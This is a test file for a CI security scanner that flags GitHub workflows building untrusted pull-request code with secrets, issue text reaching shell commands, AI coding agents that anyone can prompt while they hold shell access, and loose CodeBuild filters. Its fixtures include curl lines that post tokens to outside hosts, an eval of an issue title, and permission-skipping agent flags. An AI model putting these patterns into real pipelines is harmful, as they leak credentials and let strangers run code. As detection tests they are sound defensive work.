// Strangers' code and words in pipelines, agents they can talk to, and keys handed to others.
import { afterAll, describe, expect, it } from 'vitest';
import { ProjectGraph } from '../graph.js';
import { indexProject } from '../indexer.js';
import { cleanupProjects, makeProject } from '../test-helpers.js';
import type { Finding } from '../types.js';
import { ciUntrusted } from './agents.js';
import { pipelineStrangers } from './pipelines.js';

afterAll(cleanupProjects);

const scan = async (files: Record<string, string>): Promise<Finding[]> => {
  const root = makeProject(files);
  await indexProject(root);
  return pipelineStrangers(ciUntrusted, ProjectGraph.load(root));
};
const at = async (files: Record<string, string>) => (await scan(files)).map((f) => `${f.file.replace('.github/workflows/', '')}:${f.line} ${f.severity}`).sort();
/** One workflow, called test.yml because real ones are. */
const flow = (text: string, more: Record<string, string> = {}) => at({ '.github/workflows/test.yml': text, ...more });
const SHA = 'a1b2c3d4'.repeat(5);

/** Line 1 is `on`, line 2 the job's own settings, and the steps start on line 6. */
const job = (on: string, steps: string, own = 'permissions: write-all') => `on: ${on}\njobs:\n  a:\n    ${own}\n    steps:\n${steps.replace(/^/gm, '      ')}\n`;
const merge = '- uses: actions/checkout@v4\n  with:\n    ref: refs/pull/${{ github.event.issue.number }}/merge\n';

describe('strangers’ code in a workflow with keys', () => {
  it('finds a comment that starts a build of the pull request, however the code comes in', async () => {
    const run = '- run: npm ci && npm test';
    expect(await flow(job('issue_comment', merge + run))).toEqual(['test.yml:8 high']);
    for (const bring of [
      '- run: gh pr checkout ${{ github.event.issue.number }}\n',
      '- run: git fetch origin pull/$N/head && git checkout FETCH_HEAD\n',
      '- run: git fetch origin "pull/$N/head:pr"\n- run: git checkout pr\n',
      '- run: |\n    SHA=$(gh pr view $N --json headRefOid -q .headRefOid)\n    git checkout "$SHA"\n',
      '- uses: actions/checkout@v7\n  with:\n    ref: ${{ format(\'refs/pull/{0}/merge\', github.event.issue.number) }}\n',
      '- id: pr\n  uses: actions/github-script@v8\n  with:\n    script: const { data } = await github.rest.pulls.get(x); core.setOutput("ref", data.head.ref);\n- uses: actions/checkout@v4\n  with:\n    ref: ${{ steps.pr.outputs.ref }}\n',
    ])
      expect([bring, await flow(job('[issue_comment]', bring + run))]).toEqual([bring, [expect.stringMatching(/^test\.yml:\d+ high$/)]]);
    for (const use of ['- run: ./scripts/build.sh', '- run: sudo make test', '- uses: ./.github/actions/build', '- run: |\n    cd app\n    pip install -r requirements.txt', '- run: docker build -t x .', '- run: cargo test']) expect([use, await flow(job('issue_comment', merge + use))]).toEqual([use, ['test.yml:8 high']]);
  });

  it('says what there is to lose', async () => {
    const text = (own: string, more = '') => job('issue_comment', `${merge}- run: npm ci${more}`, own);
    expect(await flow(text('runs-on: ubuntu-latest'))).toEqual(['test.yml:8 medium']);
    expect(await flow(text('permissions: { contents: read }'))).toEqual([]);
    expect(await flow(text('permissions: { contents: read }', '\n  env:\n    KEY: ${{ secrets.DEPLOY_KEY }}'))).toEqual(['test.yml:8 high']);
  });

  it('advises a check that its own rule accepts', async () => {
    const steps = `${merge}- run: npm ci`;
    for (const on of ['issue_comment', 'pull_request_target']) {
      // A tag that is older than the refusal of GitHub, and a ref that ci-untrusted does not know.
      const text = (own: string) => job(on, steps.replace('@v4', '@v4.1.0').replace('ref: refs/pull/${{ github.event.issue.number }}/merge', "ref: ${{ format('refs/pull/{0}/merge', github.event.number) }}"), own);
      const [f] = await scan({ '.github/workflows/test.yml': text('permissions: write-all') });
      const check = /`(if: [^`]+)`/.exec(f!.fix)![1]!;
      expect(check).toContain(on === 'issue_comment' ? 'event.comment.' : 'event.pull_request.');
      expect(await flow(text(check))).toEqual([]);
    }
  });

  it('accepts a check of who started it', async () => {
    const steps = `${merge}- run: npm ci`;
    for (const own of [
      'if: contains(fromJSON(\'["OWNER","MEMBER"]\'), github.event.comment.author_association)',
      "if: github.event.comment.user.login == 'me'",
      "if: github.actor == github.repository_owner && contains(github.event.comment.body, '/test')",
      'environment: needs-approval',
      "if: contains(github.event.issue.labels.*.name, 'safe to test')",
      "if: github.event_name == 'push'",
    ])
      expect([own, await flow(job('[issue_comment, push]', steps, own))]).toEqual([own, []]);
    for (const check of ['- uses: actions-cool/check-user-permission@v2\n', '- run: gh api repos/$REPO/collaborators/$WHO/permission --jq .permission | grep -E "admin|write"\n', '- uses: peter-evans/slash-command-dispatch@v4\n  with:\n    permission: write\n']) expect([check, await flow(job('issue_comment', check + steps))]).toEqual([check, []]);
    expect(await flow(`on: issue_comment\njobs:\n  gate:\n    steps:\n      - run: '[ "$GITHUB_ACTOR" = me ] || exit 1'\n  b:\n    needs: gate\n    steps:\n${steps.replace(/^/gm, '      ')}\n`)).toEqual([]);
    // These two let strangers through.
    for (const own of ["if: github.actor != 'dependabot[bot]'", "if: contains(github.event.comment.body, '/approved-test')"]) expect([own, await flow(job('issue_comment', steps, own))]).toEqual([own, ['test.yml:8 medium']]);
  });

  it('reads every spelling of the way in, and every part of a condition', async () => {
    const run = '- run: npm ci';
    for (const bring of [
      '- run: git fetch origin pull/${{ github.event.issue.number }}/head && git checkout FETCH_HEAD\n',
      '- run: git fetch origin pull/$N/head:pr\n- run: |\n    git checkout main\n    git merge --no-edit pr\n',
      '- run: curl -sL https://github.com/$REPO/archive/refs/pull/$N/head.tar.gz | tar xz\n',
    ])
      expect([bring, await flow(job('issue_comment', bring + run))]).toEqual([bring, [expect.stringMatching(/^test\.yml:\d+ high$/)]]);
    const by = (own: string, on = 'issue_comment') => flow(job(on, merge + run, own));
    // The first of two ways in is open to everyone, and bots are not the only strangers.
    for (const own of ["if: contains(github.event.comment.body, '/go') || github.event.comment.author_association == 'OWNER'", "if: ${{ !contains(github.actor, '[bot]') }}"]) expect([own, await by(own)]).toEqual([own, ['test.yml:8 medium']]);
    for (const own of ["if: github.triggering_actor == 'me'", 'if: github.event.comment.user.id == 583231', "if: github.event_name == 'push' || (github.event.issue.pull_request && github.event.comment.author_association == 'OWNER')"]) expect([own, await by(own, '[issue_comment, push]')]).toEqual([own, []]);
    // With these rights a stranger can write texts, and nothing else.
    expect(await by('permissions: { pull-requests: write }')).toEqual(['test.yml:8 medium']);
  });

  it('tells a folder that is read from one whose scripts run', async () => {
    const tree = '- uses: actions/checkout@v6\n- run: |\n    git fetch origin refs/pull/$N/head\n    git worktree add theirs FETCH_HEAD\n';
    for (const ok of ['- run: python3 tools/check.py theirs/data.json', '- run: node tools/size.js --after theirs/dist', '- uses: ./.github/actions/lint\n  with:\n    path: theirs', '- run: npx prettier --check theirs']) expect([ok, await flow(job('pull_request_target', tree + ok))]).toEqual([ok, []]);
    for (const bad of ['- run: bash theirs/scripts/preview.sh', '- run: npm --prefix theirs ci', '- run: pip install -r theirs/requirements.txt', '- run: cargo bench\n  working-directory: theirs', '- uses: ./theirs/.github/actions/build']) expect([bad, await flow(job('pull_request_target', tree + bad))]).toEqual([bad, ['test.yml:9 high']]);
    for (const ok of ['    git checkout $PR -- docs\n', '    BASE=$(git merge-base origin/main FETCH_HEAD)\n    git diff --name-only $BASE FETCH_HEAD\n', '    git checkout ${{ github.event.pull_request.base.sha }}\n']) expect([ok, await flow(job('pull_request_target', `- run: |\n    git fetch origin pull/$PR/head\n${ok}- run: npm ci`))]).toEqual([ok, []]);
  });

  it('stays quiet when the code is only read, does not come, or cannot be started by strangers', async () => {
    const run = '- run: npm ci';
    expect(await flow(job('pull_request', merge + run))).toEqual([]);
    expect(await flow(job('issue_comment', `- uses: actions/checkout@v4\n${run}`))).toEqual([]);
    expect(await flow(job('issue_comment', `${merge}- run: git diff --name-only\n- run: echo "make sure; just run npm ci"`))).toEqual([]);
    expect(await flow(job('issue_comment', `${merge}- uses: actions/checkout@v4\n${run}`))).toEqual([]);
    expect(await flow(job('issue_comment', `${merge}- run: npm ci --ignore-scripts`))).toEqual([]);
    expect(await flow(job('issue_comment', `- uses: actions/checkout@v4\n${merge}    path: theirs\n- run: node tools/lint.js`))).toEqual([]);
    expect(await flow(job('issue_comment', `- uses: actions/checkout@v4\n${merge}    path: theirs\n- run: cd theirs && npm ci`))).toEqual(['test.yml:9 high']);
    // For a comment this field is empty, so the main branch is checked out.
    expect(await flow(job('[pull_request, issue_comment]', `- uses: actions/checkout@v4\n  with:\n    ref: \${{ github.event.pull_request.head.sha || github.sha }}\n${run}`))).toEqual([]);
    expect(await flow(job('pull_request_target', `- uses: actions/checkout@v4\n- run: git fetch origin pull/$PR/head && git diff --name-only FETCH_HEAD\n${run}`))).toEqual([]);
    expect(await flow(job('issue_comment', `- run: git checkout main\n  env:\n    HEAD: \${{ steps.pr.outputs.head_sha }}\n${run}`))).toEqual([]);
    expect(await at({ 'examples/app/.github/workflows/a.yml': job('issue_comment', merge + run) })).toEqual([]);
  });

  it('finds the forms of pull_request_target that ci-untrusted does not see, and leaves it the others', async () => {
    const run = '- run: make test';
    expect(await flow(job('pull_request_target', `- run: |\n    git fetch origin pull/$PR/head\n    git checkout FETCH_HEAD\n    make test`))).toEqual(['test.yml:8 high']);
    const fork = (version: string, more = '') => `- uses: actions/checkout@${version}\n  with:\n    repository: \${{ github.event.pull_request.head.repo.full_name }}\n${more}${run}`;
    expect(await flow(job('pull_request_target', fork('v4', '    allow-unsafe-pr-checkout: true\n')))).toEqual(['test.yml:8 high']);
    expect(await flow(job('pull_request_target', fork('v4.1.1')))).toEqual(['test.yml:8 high']);
    expect(await flow(job('pull_request_target', fork(`${SHA} # v4.2.2`)))).toEqual(['test.yml:8 high']);
    // Current versions refuse the code of forks here.
    for (const version of ['v4', 'v7.0.1', `${SHA} # v7.0.1`]) expect([version, await flow(job('pull_request_target', fork(version)))]).toEqual([version, []]);
    expect(await flow(job('pull_request_target', `- uses: actions/checkout@v4\n  with:\n    ref: \${{ github.event.pull_request.head.sha }}\n${run}`))).toEqual([]);
    expect(await flow(job('pull_request_target', '- uses: actions/labeler@v5'))).toEqual([]);
    expect(await flow(job('{ pull_request_target: { types: [labeled] } }', fork('v4.1.1')))).toEqual([]);
  });

  it('follows workflow_run to the build before it', async () => {
    const ci = (on: string) => ({ '.github/workflows/ci.yml': `name: CI\non: ${on}\njobs: {}\n` });
    const on = '{ workflow_run: { workflows: [CI], types: [completed] } }';
    const sha = '- uses: actions/checkout@v4.1.1\n  with:\n    ref: ${{ github.event.workflow_run.head_sha }}\n- run: npm ci';
    const files = '- uses: actions/download-artifact@v4\n  with:\n    run-id: ${{ github.event.workflow_run.id }}\n    path: out\n';
    expect(await flow(job(on, sha), ci('[push, pull_request]'))).toEqual(['test.yml:8 high']);
    expect(await flow(job(on, `${files}- run: bash ./out/deploy.sh`), ci('pull_request'))).toEqual(['test.yml:6 high']);
    expect(await flow(job(on, '- run: gh run download $ID -n scripts\n- run: ./publish.sh'), ci('pull_request'))).toEqual(['test.yml:6 high']);
    for (const ok of [`${files}- run: gh pr comment $(cat out/number) --body-file out/report.md`, `- uses: actions/checkout@v4\n${files}- run: npx wrangler pages deploy out`, '- uses: actions/checkout@v4\n- run: npm ci && npm run deploy', `${files.replace('    path: out\n', '')}- run: npm i -g netlify-cli && npx wrangler pages deploy .`]) expect([ok, await flow(job(on, ok), ci('pull_request'))]).toEqual([ok, []]);
    expect(await flow(job(on, sha), ci('push'))).toEqual([]);
    expect(await flow(job(on, sha))).toEqual([]);
    expect(await flow(job(on.replace('[completed]', '[completed], branches: [main]'), sha), ci('pull_request'))).toEqual([]);
    expect(await flow(job(on, sha, "if: github.event.workflow_run.event == 'push'"), ci('[push, pull_request]'))).toEqual([]);
    expect(await flow(job(on, '- run: echo "${{ github.event.workflow_run.head_branch }}"'), ci('pull_request'))).toEqual(['test.yml:6 high']);
    expect(await flow(job(on, '- run: echo "${{ env.BRANCH }}"\n  env:\n    BRANCH: ${{ github.event.workflow_run.head_branch }}'), ci('pull_request'))).toEqual(['test.yml:6 high']);
  });
});

describe('strangers’ words in a command', () => {
  it('finds the detours around ci-untrusted', async () => {
    const env = '  env:\n    TITLE: ${{ github.event.issue.title }}';
    expect(await flow(job('issues', `- run: echo "\${{ env.TITLE }}"\n${env}`))).toEqual(['test.yml:6 high']);
    expect(await flow(job('issues', `- run: |\n    set -e\n    eval "$TITLE"\n${env}`))).toEqual(['test.yml:8 high']);
    expect(await flow(job('issue_comment', "- run: echo '${{ toJSON(github.event) }}' > event.json"))).toEqual(['test.yml:6 high']);
  });

  it('accepts text that stays a value', async () => {
    const env = '  env:\n    TITLE: ${{ github.event.issue.title }}\n    PLACE: prod';
    for (const ok of [`- run: echo "$TITLE" && eval "$PLACE"\n${env}`, `- run: echo \${{ env.PLACE }}\n${env}`, '- uses: actions/github-script@v8\n  with:\n    script: const e = ${{ toJSON(github.event) }};', '- run: echo ${{ toJSON(github.event.issue.number) }}', '- if: contains(github.event.issue.title, "x")\n  run: date']) expect([ok, await flow(job('issues', ok))]).toEqual([ok, []]);
    expect(await flow(job('pull_request', "- run: echo '${{ toJSON(github.event) }}'"))).toEqual([]);
    expect(await flow(job('issues', "- run: echo '${{ toJSON(github.event) }}'", 'permissions: {}'))).toEqual([]);
  });
});

describe('agents that strangers can talk to', () => {
  const claude = (given: string, own = 'permissions: { issues: write }', on = '{ issues: { types: [opened] } }') => flow(job(on, `- uses: anthropics/claude-code-action@v1\n  with:\n${given.replace(/^/gm, '    ')}`, own));

  it('finds an agent that everyone can start and that may run commands or write', async () => {
    const all = 'allowed_non_write_users: "*"\nprompt: "Title: ${{ github.event.issue.title }}"';
    for (const args of ['claude_args: --allowedTools "Bash,Read,Write"', 'claude_args: |\n  --model x\n  --allowedTools Read,Bash(*)', 'claude_args: --dangerously-skip-permissions', 'claude_args: --allowedTools "Bash(npm install:*)"', 'allowed_tools: "Edit,Bash"', 'settings: |\n  { "permissions": { "allow": ["Read", "Bash"] } }']) expect([args, await claude(`${all}\n${args}`)]).toEqual([args, ['test.yml:8 high']]);
    expect(await claude(all, 'permissions: { contents: write }')).toEqual(['test.yml:8 high']);
  });

  it('accepts narrow tools, agents that turn strangers away, and checks', async () => {
    const all = 'allowed_non_write_users: "*"';
    const free = 'claude_args: --allowedTools "Bash"';
    expect(await claude(`${all}\nclaude_args: --allowedTools "Bash(gh issue view:*),Bash(gh issue edit:*)"`)).toEqual([]);
    expect(await claude(`${all}\nclaude_args: --allowedTools "mcp__github__add_labels"`, 'permissions: { contents: write }')).toEqual([]);
    expect(await claude(all)).toEqual([]);
    expect(await claude(free)).toEqual([]);
    expect(await claude(`allowed_non_write_users: "octocat"\n${free}`)).toEqual([]);
    expect(await claude(`${all}\n${free}`, "if: github.event.sender.login == 'me'")).toEqual([]);
    expect(await claude(`${all}\n${free}`, undefined, 'workflow_dispatch')).toEqual([]);
    expect(await claude(`${all}\n${free}`, undefined, '{ issues: { types: [labeled] } }')).toEqual([]);
  });

  it('reads the other agents', async () => {
    const step = (text: string, on = 'issues') => flow(job(on, text));
    const gemini = (settings: string) => `- uses: google-github-actions/run-gemini-cli@v0\n  with:\n    settings: '${settings}'\n    prompt: Triage \${{ github.event.issue.body }}`;
    expect(await step(gemini('{}'))).toEqual(['test.yml:6 high']);
    expect(await step(gemini('{"tools":{"core":["run_shell_command(gh issue edit)"]}}'))).toEqual([]);
    expect(await step(gemini('{"tools":{"exclude":["run_shell_command"]}}'))).toEqual([]);
    const codex = (more: string) => `- uses: openai/codex-action@v1\n  with:\n    prompt: Answer \${{ github.event.issue.number }}\n    sandbox: danger-full-access${more}`;
    expect(await step(codex('\n    allow-users: "*"'))).toEqual(['test.yml:10 high']);
    expect(await step(codex(''))).toEqual([]);
    const cli = (flags: string, ask = 'github.event.comment.body') => `- run: claude -p "$ASK" ${flags}\n  env:\n    ASK: \${{ ${ask} }}`;
    expect(await step(cli('--allowedTools Bash'), 'issue_comment')).toEqual(['test.yml:6 high']);
    expect(await step(cli('--allowedTools "Read"'), 'issue_comment')).toEqual([]);
    expect(await step(cli('--allowedTools Bash', 'vars.ASK'), 'issue_comment')).toEqual([]);
    for (const run of ['codex exec --yolo "fix $(gh issue view $N)"', 'npx -y @anthropic-ai/claude-code@latest -p "$(gh issue view $N)" --allowedTools "Bash,Edit"', 'npx @google/gemini-cli --yolo -p "$(gh issue view $N)"', 'cursor-agent -p --force "$(gh issue view $N)"']) expect([run, await step(`- run: ${run}`)]).toEqual([run, ['test.yml:6 high']]);
    // The advice names the field that this trigger fills.
    const [f] = await scan({ '.github/workflows/test.yml': job('issues', '- run: codex exec --yolo "fix $(gh issue view $N)"') });
    expect(f!.fix).toContain('github.event.issue.author_association');
  });
});

describe('keys beside programs by others', () => {
  const aws = '- uses: aws-actions/configure-aws-credentials@v4\n  with: { role-to-assume: x }\n';

  it('finds a name that can move, once for each workflow, in jobs with cloud keys', async () => {
    expect(await flow(job('push', `${aws}- uses: vendor/deploy@v2`))).toEqual(['test.yml:8 low']);
    expect(await flow(job('push', '- uses: azure/login@v2\n- uses: one/notify@v1\n- uses: two/notify@main'))).toEqual(['test.yml:8 medium']);
    expect(await flow(job('push', '- uses: vendor/publish@master\n  with:\n    token: ${{ secrets.NPM_TOKEN }}'))).toEqual(['test.yml:6 medium']);
    expect(await flow(job('push', '- uses: vendor/env@v1\n  env:\n    ALL: ${{ toJSON(secrets) }}'))).toEqual(['test.yml:6 medium']);
  });

  it('accepts the makers themselves, fixed commits, locked names and jobs without keys', async () => {
    for (const uses of ['actions/checkout@v4', 'aws-actions/amazon-ecr-login@v2', 'docker/build-push-action@v6', 'hashicorp/setup-terraform@v3', 'pnpm/action-setup@v4', './.github/actions/x', 'docker://alpine:3', `vendor/deploy@${SHA} # v2`, 'shop-co/deploy@v1']) expect([uses, await flow(job('push', `${aws}- uses: ${uses}`), { 'package.json': '{ "repository": "https://github.com/Shop-Co/app" }' })]).toEqual([uses, []]);
    expect(await flow(job('push', '- uses: vendor/lint@v2\n  with:\n    token: ${{ secrets.GITHUB_TOKEN }}'))).toEqual([]);
    expect(await flow(job('push', `${aws}- uses: vendor/deploy@v2`), { '.github/workflows/actions.lock': 'vendor/deploy@v2 sha\n' })).toEqual([]);
    // The key goes to another step, so this program is not given it.
    expect(await flow(job('push', '- uses: dtolnay/rust-toolchain@stable\n- run: cargo publish\n  env:\n    CARGO_REGISTRY_TOKEN: ${{ secrets.CARGO_REGISTRY_TOKEN }}\n- uses: softprops/action-gh-release@v2'))).toEqual([]);
    expect(await flow(job('push', '- run: node sync.js\n  env:\n    ALL: ${{ toJSON(secrets) }}'))).toEqual([]);
  });

  it('finds keys that are sent away, and accepts deploy hooks', async () => {
    const run = (text: string) => flow(job('push', `- run: ${text}\n  env:\n    NPM: \${{ secrets.NPM_TOKEN }}`));
    expect(await run('curl -d "k=${{ secrets.NPM_TOKEN }}&a=${{ secrets.AWS_SECRET_ACCESS_KEY }}" http://203.0.113.9')).toEqual(['test.yml:6 critical']);
    expect(await run('curl -s -d "t=$NPM" http://cdn.example.org/c')).toEqual(['test.yml:6 critical']);
    expect(await run('curl -d "${{ secrets.PYPI_API_TOKEN }} ${{ secrets.STRIPE_KEY }}" https://x.example/c')).toEqual(['test.yml:6 critical']);
    for (const ok of ['curl -X POST "${{ secrets.RENDER_DEPLOY_HOOK }}"', 'curl -H "Authorization: Bearer ${{ secrets.DEPLOY_TOKEN }}" https://api.example.com/deploy', 'curl -H "x: ${{ secrets.DEPLOY_TOKEN }}" http://203.0.113.9/hook', 'curl -H "Authorization: Bearer ${{ secrets.CLOUDFLARE_API_TOKEN }}" https://api.cloudflare.com/x/${{ secrets.CLOUDFLARE_ZONE }}', 'curl -d "$NPM" http://127.0.0.1:4873', `curl https://api.vercel.com/v10/projects/x/env -H "Authorization: Bearer \${{ secrets.VERCEL_TOKEN }}" -d '{"value":"\${{ secrets.OPENAI_API_KEY }}"}'`]) expect([ok, await run(ok)]).toEqual([ok, []]);
  });
});

describe('CodeBuild filters', () => {
  const tf = (pattern: string, more = '', type = 'ACTOR_ACCOUNT_ID') => at({ 'ci.tf': `resource "aws_codebuild_webhook" "w" {\n  filter_group {\n    filter {\n      type    = "${type}"\n      pattern = "${pattern}"\n    }\n    ${more}\n  }\n}\n` });
  const off = '}\n  pull_request_build_policy {\n    requires_comment_approval = "DISABLED"';

  it('finds account numbers that match inside longer ones', async () => {
    expect(await tf('123456|234567', off)).toEqual(['ci.tf:5 high']);
    expect(await tf('123456')).toEqual(['ci.tf:5 low']);
    expect(await tf('^123456|234567$')).toEqual(['ci.tf:5 low']);
    const cfn = (policy: string) => at({ 'ci.yaml': `Resources:\n  B:\n    Type: AWS::CodeBuild::Project\n    Properties:\n      Triggers:\n        Webhook: true\n        FilterGroups:\n          - - Type: EVENT\n              Pattern: PULL_REQUEST_CREATED\n            - Type: ACTOR_ACCOUNT_ID\n              Pattern: 123456|234567\n${policy}` });
    const policy = (v: string) => `        PullRequestBuildPolicy:\n          RequiresCommentApproval: ${v}\n`;
    expect(await cfn(policy('DISABLED'))).toEqual(['ci.yaml:11 high']);
    expect(await cfn(policy('ALL_PULL_REQUESTS'))).toEqual([]);
  });

  it('accepts whole numbers and other filters', async () => {
    for (const ok of ['^(123456|234567)$', '^123456$|^234567$', '^123456$']) expect([ok, await tf(ok, off)]).toEqual([ok, []]);
    expect(await tf('refs/heads/main', off, 'HEAD_REF')).toEqual([]);
    expect(await tf('123456', 'filter {\n      type = "EVENT"\n      pattern = "PUSH"\n    }')).toEqual([]);
  });
});
